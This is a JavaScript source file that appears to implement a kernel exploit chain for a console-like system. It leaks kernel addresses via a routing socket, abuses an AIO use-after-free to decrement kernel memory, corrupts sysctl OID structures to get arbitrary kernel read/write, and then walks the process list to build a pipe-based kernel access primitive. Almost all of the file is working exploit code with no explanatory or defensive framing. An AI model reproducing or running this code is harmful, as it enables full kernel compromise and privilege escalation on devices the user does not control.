//#region Constants
const RTM_GET = 4;
const RTM_VERSION = 5;
const RTA_DST = 1;
const RTA_GATEWAY = 2;
const RTA_AUTHOR = 0x40;
const STACK_LEN = 0x58;
const LEAK_LEN = 0xff;

const NUM_WORKER = 2;

const AIO_OP_CANCEL = 1;
const AIO_OP_WAIT = 2;
const AIO_OP_POLL = 4;
const AIO_OP_DELETE = 8;

const AIO_MAX_NUM = 0x80;
const AIO_WAIT_DEFAULT = 0;
const AIO_WAIT_AND = 1;
const AIO_CMD_READ = 1;
const AIO_CMD_MULTI = 0x1000;
const AIO_CMD_READ_MULTI = AIO_CMD_READ | AIO_CMD_MULTI;
const AIO_PRIORITY_HIGH = 3;

const uaf_ids = [];
const block_ss = new Array(2);
const block_ids = new Uint32Array(NUM_WORKER);
const outs = new Uint32Array(AIO_MAX_NUM);

let wait_mode;
const timeout = new Uint32Array(1);

let msg;
let reqs1;
let cpus_mib;
let maxcpus_mib;
let topology_mib;
let kernel_base;
let allproc;

fn.sendmsg = new NativeFunction(0x1c, 'bint');
fn.aio_multi_delete = new NativeFunction(0x296, 'number');
fn.aio_multi_wait = new NativeFunction(0x297, 'number');
fn.aio_multi_poll = new NativeFunction(0x298, 'number');
fn.aio_multi_cancel = new NativeFunction(0x29a, 'number');
fn.aio_submit_cmd = new NativeFunction(0x29d, 'number');
//#endregion
//#region Functions
function build_reqs1(count, fd = -1) {
  mem.bset(reqs1.addr, SceKernelAioRWRequest.sizeof * AIO_MAX_NUM);
  for (let i = 0; i < count; i++) {
    reqs1[i].nbyte = fd === -1 ? 0 : 1;
    reqs1[i].fd = fd;
  }
}

async function spray_aio(num_reqs, ids) {
  const ids_addr = ids.buffer.data();

  for (let offset = 0; offset < ids.length; offset += num_reqs) {
    const ids_offset_addr = ids_addr.add(offset * Uint32Array.BYTES_PER_ELEMENT);

    await fn.aio_submit_cmd.invoke(AIO_CMD_READ_MULTI, reqs1.addr, num_reqs, AIO_PRIORITY_HIGH, ids_offset_addr);
  }
}

async function process_aio(op, ids, start = 0, count = ids.length - start) {
  const ids_addr = ids.buffer.data();
  const results_addr = outs.buffer.data();

  while (count > 0) {
    const step = Math.min(count, AIO_MAX_NUM);
    const ids_offset_addr = ids_addr.add(start * Uint32Array.BYTES_PER_ELEMENT);

    if (op & AIO_OP_CANCEL) {
      await fn.aio_multi_cancel.invoke(ids_offset_addr, step, results_addr);
    }

    if (op & AIO_OP_WAIT) {
      await fn.aio_multi_wait.invoke(ids_offset_addr, step, results_addr, wait_mode, timeout.buffer.data());
    }

    if (op & AIO_OP_POLL) {
      await fn.aio_multi_poll.invoke(ids_offset_addr, step, results_addr);
    }

    if (op & AIO_OP_DELETE) {
      await fn.aio_multi_delete.invoke(ids_offset_addr, step, results_addr);
    }

    count -= step;
    start += step;
  }
}

async function sysctl_read(mib) {
  const out = new Uint32Array(1);
  const len = new Uint32Array([out.byteLength]);

  if ((await fn.sysctl.invoke(mib.buffer.data(), mib.length, out.buffer.data(), len.buffer.data(), 0, 0)) === -1) {
    throw new SyscallError('Unable to sysctl !!');
  }

  if (len[0] !== out.byteLength) {
    throw new Error(`sysctl read mismatch, expected ${out.byteLength} got ${len[0]} !!`);
  }

  return out[0];
}

async function sysctl_write(mib, value) {
  const input = new Uint32Array([value]);

  if ((await fn.sysctl.invoke(mib.buffer.data(), mib.length, 0, 0, input.buffer.data(), input.byteLength)) === -1) {
    throw new SyscallError('Unable to sysctl write !!');
  }
}

async function kread32(addr_lo) {
  if (addr_lo === 0) {
    throw new Error('Empty addr !!');
  }

  await sysctl_write(cpus_mib, addr_lo);
  return await sysctl_read(maxcpus_mib);
}

async function kwrite32(addr_lo, value) {
  if (addr_lo === 0) {
    throw new Error('Empty addr !!');
  }

  await sysctl_write(cpus_mib, addr_lo);
  await sysctl_write(maxcpus_mib, value);
}

async function kread64(addr) {
  if (addr.eq(0)) {
    throw new Error('Empty addr !!');
  }

  await sysctl_write(topology_mib, addr.hi);

  await sysctl_write(cpus_mib, addr.lo);
  const lo = await sysctl_read(maxcpus_mib);

  await sysctl_write(cpus_mib, addr.lo + 4);
  const hi = await sysctl_read(maxcpus_mib);

  return new BInt(hi, lo);
}

async function kwrite64(addr, value) {
  if (addr.eq(0)) {
    throw new Error('Empty addr !!');
  }

  await sysctl_write(topology_mib, addr.hi);

  await sysctl_write(cpus_mib, addr.lo);
  await sysctl_write(maxcpus_mib, value.lo);

  await sysctl_write(cpus_mib, addr.lo + 4);
  await sysctl_write(maxcpus_mib, value.hi);
}

async function aio_uaf_arb_dec(targets) {
  if (targets.length === 0) {
    throw new Error('Empty targets !!');
  }

  const num_reqs = targets.length + 2;
  const req_ids = new Uint32Array(num_reqs);

  const waiter_size = num_reqs * 0x38;
  const iov_size = waiter_size.alignUp(iovec.sizeof);
  const iov = iovec.new(mem.alloc(iov_size));

  msg.msg_iov = iov.addr;
  msg.msg_iovlen = iov_size / iovec.sizeof;

  try {
    build_reqs1(num_reqs);
    await spray_aio(num_reqs, req_ids);

    await process_aio(AIO_OP_POLL, req_ids);
    await process_aio(AIO_OP_WAIT, req_ids);

    let cancel_index = 1;
    for (const target of targets) {
      iov[0].iov_base = target;
      iov[1].iov_base = kernel_base.add(impl.k_ntpadj_lock);

      for (let i = 0; i < 0x100; i++) {
        await fn.sendmsg.invoke(0, msg.addr, 0);
      }

      await process_aio(AIO_OP_CANCEL, req_ids, cancel_index++, 1);
      await process_aio(AIO_OP_POLL, req_ids);
    }

    uaf_ids.push(...req_ids);
  } catch (e) {
    logger.error(e.message);
    logger.error(e.stack);
  } finally {
    mem.free(iov.addr);
    mem.bset(msg.addr, msghdr.sizeof, 0);
  }
}

async function init() {
  await pin_to_core(MAIN_CORE);
  await set_rtprio(RTP);
  reqs1 = SceKernelAioRWRequest.new(mem.alloc(SceKernelAioRWRequest.sizeof * AIO_MAX_NUM));
  msg = msghdr.new();
  await make_karw_pipe();
  [block_ss[0], block_ss[1]] = await make_socketpair(AF_UNIX, SOCK_STREAM);
  timeout[0] = 1;
  wait_mode = AIO_WAIT_DEFAULT;
  cpus_mib = await name2oid('kern.smp.cpus');
  maxcpus_mib = await name2oid('kern.smp.maxcpus');
  topology_mib = await name2oid('kern.smp.topology');
}

async function cleanup() {
  for (const fd of block_ss) {
    await close_fd(fd);
  }

  if (block_ids.some((v) => v !== 0)) {
    timeout[0] = 0;
    wait_mode = AIO_WAIT_AND;
    await process_aio(AIO_OP_WAIT | AIO_OP_DELETE, block_ids);
  }

  if (uaf_ids.some((v) => v !== 0)) {
    const ids = new Uint32Array(uaf_ids);
    await process_aio(AIO_OP_CANCEL | AIO_OP_POLL | AIO_OP_DELETE, ids);
    uaf_ids.fill(0);
  }

  await free_karw_pipe();

  if (reqs1 !== undefined) {
    mem.free(reqs1.addr);
  }

  if (msg !== undefined) {
    mem.free(msg.addr);
  }
}

async function setup() {
  build_reqs1(NUM_WORKER, block_ss[0]);
  await spray_aio(NUM_WORKER, block_ids);
  await process_aio(AIO_OP_POLL, block_ids);
}

async function leak_kaddrs() {
  const leak_fd = await make_socket(AF_ROUTE, SOCK_RAW);
  const msg = rtmsg.new();
  const rtm = msg.rtm;

  rtm.rtm_msglen = rt_msghdr.sizeof;
  rtm.rtm_version = RTM_VERSION;
  rtm.rtm_type = RTM_GET;
  rtm.rtm_addrs = RTA_DST | RTA_GATEWAY | RTA_AUTHOR;
  rtm.rtm_seq = 0x1234;

  const dst_addr = sockaddr_in.new(msg.addr.add(rtm.rtm_msglen));
  dst_addr.sin_len = sockaddr_in.sizeof;
  dst_addr.sin_family = AF_INET;
  dst_addr.sin_addr = 0x0100007f;
  rtm.rtm_msglen += sockaddr_in.sizeof;

  const gateway_addr = sockaddr_in.new(msg.addr.add(rtm.rtm_msglen));
  gateway_addr.sin_len = STACK_LEN;
  gateway_addr.sin_family = AF_INET;
  rtm.rtm_msglen += STACK_LEN;

  const author_addr = sockaddr_in.new(msg.addr.add(rtm.rtm_msglen));
  author_addr.sin_len = LEAK_LEN;
  author_addr.sin_family = AF_INET6;
  rtm.rtm_msglen += LEAK_LEN;

  if ((await fn.write.invoke(leak_fd, msg.addr, rtm.rtm_msglen)).eq(-1)) {
    throw new SyscallError(`Unable to write to fd ${leak_fd} !!`);
  }

  if ((await fn.read.invoke(leak_fd, msg.addr, rtm.rtm_msglen)).eq(-1)) {
    throw new SyscallError(`Unable to read from fd ${leak_fd} !!`);
  }

  if ((await fn.close.invoke(leak_fd)) === -1) {
    throw new SyscallError(`Unable to close fd ${leak_fd} !!`);
  }
  const stack_offset = rt_msghdr.sizeof + sockaddr_in.sizeof + STACK_LEN;

  if (rtm.rtm_msglen < stack_offset) {
    mem.free(msg.addr);
    throw new Error('Unable to leak kernel stack !!');
  }

  const stack_size = rtm.rtm_msglen - stack_offset;
  const stack_buf = new ArrayBuffer(stack_size);
  const stack_view = new DataView(stack_buf);

  mem.copy(stack_buf.data(), msg.addr.add(stack_offset), stack_size);
  mem.free(msg.addr);

  const rtmsg2_ret = stack_view.getBInt(0x98, true);
  kernel_base = rtmsg2_ret.sub(impl.k_route_output_rtmsg2_ret);
  allproc = kernel_base.add(impl.k_allproc);
}

async function make_karw() {
  const cpus_oid_addr = kernel_base.add(impl.k_sysctl___kern_smp_cpus);
  const maxcpus_oid_addr = cpus_oid_addr.sub(0x128);
  const topology_oid_addr = cpus_oid_addr.add(0x60);

  await aio_uaf_arb_dec([
    cpus_oid_addr.add(0x21),
    cpus_oid_addr.add(0x1f),
    maxcpus_oid_addr.add(0x58),
    maxcpus_oid_addr.add(0x1f),
  ]);

  const maxcpus_arg1_lo = await sysctl_read(cpus_mib);
  if (maxcpus_arg1_lo <= 0x10) {
    throw new Error('Unable to setup krw master lo');
  }

  const topology_arg1_lo = await kread32(topology_oid_addr.add(0x20).lo);
  if (topology_arg1_lo <= 0x10) {
    throw new Error('Unable to setup krw master hi');
  }

  const topology_kind_old = await kread32(topology_oid_addr.add(0x1c).lo);
  const topology_kind_new = ((topology_kind_old & 0xffffff) | (0x7f << 24)) >>> 0;

  await kwrite32(topology_oid_addr.add(0x1c).lo, topology_kind_new);
  await kwrite32(topology_oid_addr.add(0x58).lo, 1);
  await kwrite32(topology_oid_addr.add(0x20).lo, maxcpus_oid_addr.add(0x24).lo);

  const pid = await fn.getpid.invoke();
  let proc = await kread64(allproc);
  while (proc.neq(0)) {
    if ((await kread64(proc.add(k_proc_pid))).lo === pid) break;

    proc = await kread64(proc);
  }

  const proc_fd = await kread64(proc.add(0x48));
  fdt_ofiles = (await kread64(proc_fd)).add(k_filedesc_fdt_ofiles);

  const master_fp = await kread64(fdt_ofiles.add(master_pipe[0] * k_filedesc_sizeof));
  const victim_fp = await kread64(fdt_ofiles.add(victim_pipe[0] * k_filedesc_sizeof));
  const master_data = await kread64(master_fp);
  const victim_data = await kread64(victim_fp);

  await kwrite64(master_data.add(0x10), victim_data);

  kv = new KernelView(master_pipe, victim_pipe);
  await kv.init();
  await inc_karw_pipe_refcnt();

  await kview(cpus_oid_addr).setUint8(0x1f, 0x80, true);
  await kview(cpus_oid_addr).setBInt(0x20, cpus_oid_addr.sub(8), true);
  await kview(cpus_oid_addr).setUint32(0x5c, 0, true);

  await kview(maxcpus_oid_addr).setUint8(0x1f, 0x80, true);
  await kview(maxcpus_oid_addr).setUint32(0x20, maxcpus_arg1_lo, true);
  await kview(maxcpus_oid_addr).setInt32(0x24, -1, true);
  await kview(maxcpus_oid_addr).setUint32(0x58, 0, true);
  await kview(maxcpus_oid_addr).setUint32(0x5c, 0, true);

  await kview(topology_oid_addr).setUint8(0x1f, 0x80, true);
  await kview(topology_oid_addr).setUint32(0x20, topology_arg1_lo, true);
  await kview(topology_oid_addr).setInt32(0x24, -1, true);
  await kview(topology_oid_addr).setUint32(0x58, 0, true);
  await kview(topology_oid_addr).setUint32(0x5c, 0, true);
}

async function remove_uaf_waiter_from_aio(ids) {
  await find_all_proc();

  const proc = await pfind(await fn.getpid.invoke());
  const aio_table = await kview(proc).getBInt(impl.k_aio_table, true);

  const find_entry = async (id) => {
    const bucket_offset = Math.floor((id % 0x2000) / 0x80) * 8;
    const entry_offset = (id % 0x80) * 0x30;
    const bucket = await kview(aio_table).getBInt(bucket_offset, true);

    return await kview(bucket).getBInt(entry_offset + 0x10, true);
  };

  const is_multi = ids.every((id) => id % 0x2000 === ids[0] % 0x2000);
  if (is_multi) {
    const aio_entry = await find_entry(ids[0]);
    const reqs_num = await kview(aio_entry).getUint16(0, true);
    const aio_spinfo = await kview(aio_entry).getBInt(0x28, true);

    if (reqs_num !== ids.length) {
      throw new Error('AIO reqs count mismatch !!');
    }

    for (let i = 0; i < reqs_num; i++) {
      const aio_request = await kview(aio_spinfo).getBInt(i * 8, true);
      const aio_batch = await kview(aio_request).getBInt(0x20, true);
      await kview(aio_batch).setBInt(0x50, 0, true);
    }
  } else {
    for (const id of ids) {
      const aio_entry = await find_entry(id);
      const aio_batch = await kview(aio_entry).getBInt(0x10, true);
      await kview(aio_batch).setBInt(0x50, 0, true);
    }
  }
}

async function exploit_main() {
  try {
    await init();
    await setup();
    await leak_kaddrs();
    await make_karw();
    await remove_uaf_waiter_from_aio(uaf_ids);
  } finally {
    try {
      await cleanup();
    } catch (cleanup_err) {
      logger.error(`Unable to cleanup: ${cleanup_err}`);
    }
  }
}
//#endregion
//#region Structs
const iovec = new Struct('iovec', [
  { type: 'Uint64', name: 'iov_base' },
  { type: 'Uint64', name: 'iov_len' },
]);

const msghdr = new Struct('msghdr', [
  { type: 'Uint64', name: 'msg_name' },
  { type: 'Uint32', name: 'msg_namelen' },
  { type: 'iovec*', name: 'msg_iov' },
  { type: 'Int32', name: 'msg_iovlen' },
  { type: 'Uint64', name: 'msg_control' },
  { type: 'Uint32', name: 'msg_controllen' },
  { type: 'Int32', name: 'msg_flags' },
]);

const rt_metrics = new Struct('rt_metrics', [
  { type: 'Uint64', name: 'rmx_locks' },
  { type: 'Uint64', name: 'rmx_mtu' },
  { type: 'Uint64', name: 'rmx_hopcount' },
  { type: 'Uint64', name: 'rmx_expire' },
  { type: 'Uint64', name: 'rmx_recvpipe' },
  { type: 'Uint64', name: 'rmx_sendpipe' },
  { type: 'Uint64', name: 'rmx_ssthresh' },
  { type: 'Uint64', name: 'rmx_rtt' },
  { type: 'Uint64', name: 'rmx_rttvar' },
  { type: 'Uint64', name: 'rmx_pksent' },
  { type: 'Uint64', name: 'rmx_weight' },
  { type: 'Uint64', name: 'rmx_filler', count: 3 },
]);

const rt_msghdr = new Struct('rt_msghdr', [
  { type: 'Uint16', name: 'rtm_msglen' },
  { type: 'Uint8', name: 'rtm_version' },
  { type: 'Uint8', name: 'rtm_type' },
  { type: 'Uint16', name: 'rtm_index' },
  { type: 'Int32', name: 'rtm_flags' },
  { type: 'Int32', name: 'rtm_addrs' },
  { type: 'Int32', name: 'rtm_pid' },
  { type: 'Int32', name: 'rtm_seq' },
  { type: 'Int32', name: 'rtm_errno' },
  { type: 'Int32', name: 'rtm_fmask' },
  { type: 'Uint64', name: 'rtm_inits' },
  { type: 'rt_metrics', name: 'rtm_rmx' },
]);

const rtmsg = new Struct('rtmsg', [
  { type: 'rt_msghdr', name: 'rtm' },
  { type: 'Uint8', name: 'space', count: 512 },
]);

const SceKernelAioResult = new Struct('SceKernelAioResult', [
  { type: 'Int64', name: 'return_value' },
  { type: 'Int32', name: 'state' },
  { type: 'Uint32', name: '_pad' },
]);

const SceKernelAioRWRequest = new Struct('SceKernelAioRWRequest', [
  { type: 'Uint64', name: 'offset' },
  { type: 'Uint64', name: 'nbyte' },
  { type: 'Uint64', name: 'buf' },
  { type: 'SceKernelAioResult*', name: 'result' },
  { type: 'Int32', name: 'fd' },
]);
//#endregion
